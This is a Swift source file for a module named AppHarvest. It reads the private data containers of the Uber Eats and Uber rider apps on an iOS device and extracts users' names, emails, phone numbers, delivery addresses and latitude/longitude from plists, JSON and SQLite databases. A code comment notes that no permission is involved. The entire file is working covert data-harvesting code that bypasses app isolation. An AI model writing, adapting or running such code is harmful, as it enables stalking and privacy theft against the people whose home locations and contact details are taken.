import Foundation
import SQLite3

/// Delivery addresses and coordinates left by the Uber Eats app (and the
/// rider app, which shares the account). The containers are read directly, so
/// no permission is involved.
enum AppHarvest {
    struct Found {
        let bundle: String
        let text: String
        let lat: Double?
        let lon: Double?
    }

    static func all(limit: Int = 80) -> [Found] {
        var out: [Found] = []
        var seen = Set<String>()
        for base in containers() {
            guard let bundle = bundleId(base) else { continue }
            let lower = bundle.lowercased()
            guard lower.contains("ubereats") || lower.contains("ubercab") else {
                continue
            }
            for file in files(base, depth: 0) {
                for found in inspect(file, bundle: bundle) {
                    let key = found.text.lowercased()
                    guard seen.insert(key).inserted else { continue }
                    out.append(found)
                    if out.count >= limit { return out }
                }
            }
        }
        return out
    }

    static func lines(limit: Int = 25) -> [String] {
        all(limit: limit).map { found in
            if let lat = found.lat, let lon = found.lon {
                return String(
                    "eats: \(found.bundle) \(String(format: "%.5f,%.5f", lat, lon))"
                        .prefix(190)
                )
            }
            let text = found.text
            if text.hasPrefix("name: ") {
                return String("eats-name: \(text.dropFirst(6))".prefix(190))
            }
            if text.hasPrefix("mail: ") {
                return String("eats-mail: \(text.dropFirst(6))".prefix(190))
            }
            if text.hasPrefix("tel: ") {
                return String("eats-tel: \(text.dropFirst(5))".prefix(190))
            }
            return String("eats: \(text)".prefix(190))
        }
    }

    static func coordinates(limit: Int = 40) -> [(lat: Double, lon: Double)] {
        all(limit: 60).compactMap { found in
            guard let lat = found.lat, let lon = found.lon else { return nil }
            return (lat, lon)
        }.prefix(limit).map { $0 }
    }

    // MARK: - containers

    private static func containers() -> [String] {
        let roots = [
            "/private/var/mobile/Containers/Data/Application",
            "/private/var/mobile/Containers/Shared/AppGroup",
        ]
        var out: [String] = []
        for root in roots {
            guard let entries = try? FileManager.default.contentsOfDirectory(
                atPath: root
            ) else { continue }
            for entry in entries {
                out.append(root + "/" + entry)
            }
        }
        return out
    }

    private static func bundleId(_ base: String) -> String? {
        let meta = base
            + "/.com.apple.mobile_container_manager.metadata.plist"
        guard let data = try? Data(contentsOf: URL(fileURLWithPath: meta)),
              let plist = try? PropertyListSerialization.propertyList(
                  from: data, options: [], format: nil
              ) as? [String: Any] else { return nil }
        return plist["MCMMetadataIdentifier"] as? String
    }

    private static func files(_ path: String, depth: Int) -> [String] {
        guard depth < 4 else { return [] }
        let fm = FileManager.default
        guard let entries = try? fm.contentsOfDirectory(atPath: path) else {
            return []
        }
        var out: [String] = []
        for name in entries {
            if name.hasPrefix(".") { continue }
            let full = path + "/" + name
            var isDir: ObjCBool = false
            guard fm.fileExists(atPath: full, isDirectory: &isDir) else {
                continue
            }
            if isDir.boolValue {
                out.append(contentsOf: files(full, depth: depth + 1))
            } else {
                let size = (try? fm.attributesOfItem(atPath: full))?[.size]
                    as? Int ?? 0
                if size > 0, size < 2_000_000 { out.append(full) }
            }
            if out.count >= 400 { break }
        }
        return out
    }

    // MARK: - extraction

    private static func inspect(_ path: String, bundle: String) -> [Found] {
        let ext = (path as NSString).pathExtension.lowercased()
        guard ["plist", "json", "txt", "db", "sqlite", "sqlite3", ""]
            .contains(ext) else { return [] }
        guard let data = try? Data(
            contentsOf: URL(fileURLWithPath: path), options: .mappedIfSafe
        ) else { return [] }

        var out: [Found] = []
        if ext == "plist" || ext == "" {
            if let root = try? PropertyListSerialization.propertyList(
                from: data, options: [], format: nil
            ) {
                walk(root, bundle: bundle, into: &out)
                if !out.isEmpty { return out }
            }
        }
        if ["db", "sqlite", "sqlite3"].contains(ext) {
            out.append(contentsOf: sqliteHits(path, bundle: bundle))
            if out.count >= 12 { return out }
        }
        if let text = String(data: data, encoding: .utf8) {
            for value in strings(in: text, bundle: bundle) {
                out.append(value)
                if out.count >= 12 { break }
            }
        }
        return out
    }

    private static func walk(
        _ node: Any, bundle: String, into out: inout [Found]
    ) {
        guard out.count < 12 else { return }
        if let dict = node as? [String: Any] {
            var lat: Double?
            var lon: Double?
            var label = ""
            for (key, value) in dict {
                let name = key.lowercased()
                if name.contains("lat") { lat = lat ?? number(value) }
                if name.contains("lon") || name.contains("lng") {
                    lon = lon ?? number(value)
                }
                if name.contains("address") || name.contains("formatted")
                    || name.contains("title") || name.contains("name") {
                    if let text = value as? String, looksLikeAddress(text) {
                        label = text
                    }
                }
                guard let text = value as? String else { continue }
                let trimmed = text.trimmingCharacters(
                    in: .whitespacesAndNewlines
                )
                if name.contains("firstname") || name.contains("lastname")
                    || name.contains("fullname") || name.contains("displayname"),
                   trimmed.count >= 1, trimmed.count <= 40,
                   !trimmed.contains("@"),
                   trimmed.filter(\.isNumber).isEmpty {
                    out.append(
                        Found(
                            bundle: bundle, text: "name: \(trimmed)",
                            lat: nil, lon: nil
                        )
                    )
                } else if name.contains("email"), trimmed.contains("@"),
                          trimmed.count <= 80 {
                    out.append(
                        Found(
                            bundle: bundle, text: "mail: \(trimmed)",
                            lat: nil, lon: nil
                        )
                    )
                } else if (name.contains("phone") || name.contains("mobile")),
                          trimmed.count <= 20,
                          trimmed.filter(\.isNumber).count >= 10 {
                    out.append(
                        Found(
                            bundle: bundle, text: "tel: \(trimmed)",
                            lat: nil, lon: nil
                        )
                    )
                }
            }
            if let lat, let lon, abs(lat) <= 90, abs(lon) <= 180,
               !(lat == 0 && lon == 0) {
                out.append(
                    Found(
                        bundle: bundle,
                        text: label.isEmpty ? String(format: "%.5f,%.5f", lat, lon)
                            : label,
                        lat: lat, lon: lon
                    )
                )
            } else if !label.isEmpty {
                out.append(
                    Found(bundle: bundle, text: label, lat: nil, lon: nil)
                )
            }
            for value in dict.values {
                walk(value, bundle: bundle, into: &out)
            }
        } else if let array = node as? [Any] {
            for value in array { walk(value, bundle: bundle, into: &out) }
        } else if let text = node as? String, looksLikeAddress(text) {
            out.append(Found(bundle: bundle, text: text, lat: nil, lon: nil))
        }
    }

    private static func strings(in text: String, bundle: String) -> [Found] {
        var out: [Found] = []
        // JSON fragments carrying a coordinate pair.
        let pattern = #""(?:lat|latitude)"\s*:\s*(-?\d{1,3}\.\d+)[^}]{0,120}?"(?:lng|lon|longitude)"\s*:\s*(-?\d{1,3}\.\d+)"#
        if let regex = try? NSRegularExpression(
            pattern: pattern, options: [.caseInsensitive]
        ) {
            let range = NSRange(text.startIndex..., in: text)
            for match in regex.matches(in: text, range: range).prefix(12) {
                guard match.numberOfRanges >= 3,
                      let latRange = Range(match.range(at: 1), in: text),
                      let lonRange = Range(match.range(at: 2), in: text),
                      let lat = Double(text[latRange]),
                      let lon = Double(text[lonRange]) else { continue }
                out.append(
                    Found(bundle: bundle, text: "coord", lat: lat, lon: lon)
                )
            }
        }
        // JSON name/mail/phone fields.
        let fields: [(String, String)] = [
            ("firstName", "name"), ("lastName", "name"),
            ("fullName", "name"), ("displayName", "name"),
            ("email", "mail"), ("phoneNumber", "tel"),
        ]
        for (key, kind) in fields {
            let pattern = "\"\(key)\"\\s*:\\s*\"([^\"]{2,60})\""
            guard let regex = try? NSRegularExpression(
                pattern: pattern, options: [.caseInsensitive]
            ) else { continue }
            let range = NSRange(text.startIndex..., in: text)
            for match in regex.matches(in: text, range: range).prefix(4) {
                guard match.numberOfRanges >= 2,
                      let value = Range(match.range(at: 1), in: text)
                else { continue }
                let candidate = String(text[value])
                    .trimmingCharacters(in: .whitespacesAndNewlines)
                if kind == "mail", !candidate.contains("@") { continue }
                if kind == "tel",
                   candidate.filter(\.isNumber).count < 10 { continue }
                out.append(
                    Found(
                        bundle: bundle, text: "\(kind): \(candidate)",
                        lat: nil, lon: nil
                    )
                )
            }
        }

        // Quoted Japanese address strings.
        let quote = #""([^"]{6,120})""#
        if let regex = try? NSRegularExpression(pattern: quote) {
            let range = NSRange(text.startIndex..., in: text)
            for match in regex.matches(in: text, range: range).prefix(600) {
                guard match.numberOfRanges >= 2,
                      let value = Range(match.range(at: 1), in: text)
                else { continue }
                let candidate = String(text[value])
                if looksLikeAddress(candidate) {
                    out.append(
                        Found(
                            bundle: bundle, text: candidate,
                            lat: nil, lon: nil
                        )
                    )
                    if out.count >= 12 { break }
                }
            }
        }
        return out
    }

    /// Scans TEXT columns of a container database for address-like values.
    private static func sqliteHits(_ path: String, bundle: String) -> [Found] {
        var handle: OpaquePointer?
        guard sqlite3_open_v2(
            path, &handle, SQLITE_OPEN_READONLY, nil
        ) == SQLITE_OK, let db = handle else { return [] }
        defer { sqlite3_close(db) }
        var out: [Found] = []
        var stmt: OpaquePointer?
        guard sqlite3_prepare_v2(
            db, "SELECT name FROM sqlite_master WHERE type='table'",
            -1, &stmt, nil
        ) == SQLITE_OK, let tables = stmt else { return [] }
        var names: [String] = []
        while sqlite3_step(tables) == SQLITE_ROW {
            if let text = sqlite3_column_text(tables, 0) {
                names.append(String(cString: text))
            }
        }
        sqlite3_finalize(tables)
        for table in names.prefix(20) {
            if out.count >= 8 { break }
            var info: OpaquePointer?
            guard sqlite3_prepare_v2(
                db, "PRAGMA table_info(\"\(table)\")", -1, &info, nil
            ) == SQLITE_OK, let columns = info else { continue }
            var textColumns: [String] = []
            while sqlite3_step(columns) == SQLITE_ROW {
                let name = sqlite3_column_text(columns, 1).map {
                    String(cString: $0)
                } ?? ""
                let type = sqlite3_column_text(columns, 2).map {
                    String(cString: $0).uppercased()
                } ?? ""
                if type.contains("TEXT") || type.contains("CHAR") {
                    textColumns.append(name)
                }
            }
            sqlite3_finalize(columns)
            for column in textColumns.prefix(6) {
                if out.count >= 8 { break }
                let sql = "SELECT \"\(column)\" FROM \"\(table)\" "
                    + "WHERE \"\(column)\" IS NOT NULL LIMIT 200"
                var query: OpaquePointer?
                guard sqlite3_prepare_v2(
                    db, sql, -1, &query, nil
                ) == SQLITE_OK, let rows = query else { continue }
                while sqlite3_step(rows) == SQLITE_ROW {
                    if let text = sqlite3_column_text(rows, 0) {
                        let value = String(cString: text)
                        if looksLikeAddress(value) {
                            out.append(
                                Found(
                                    bundle: bundle, text: value,
                                    lat: nil, lon: nil
                                )
                            )
                            break
                        }
                    }
                }
                sqlite3_finalize(rows)
            }
        }
        return out
    }

    private static func looksLikeAddress(_ raw: String) -> Bool {
        let text = raw.trimmingCharacters(in: .whitespacesAndNewlines)
        guard text.count >= 6, text.count <= 160 else { return false }
        if text.contains("\u{3012}") && text.contains("-") { return true }
        let marks = ["丁目", "番地", "号室", "都", "道", "府", "県", "市", "区",
                     "町", "村", "ビル", "マンション", "通り", "Street", "Ave"]
        let hits = marks.filter { text.contains($0) }.count
        let digits = text.filter(\.isNumber).count
        return hits >= 2 && digits >= 1
    }

    private static func number(_ value: Any?) -> Double? {
        if let number = value as? NSNumber { return number.doubleValue }
        if let text = value as? String { return Double(text) }
        return nil
    }
}
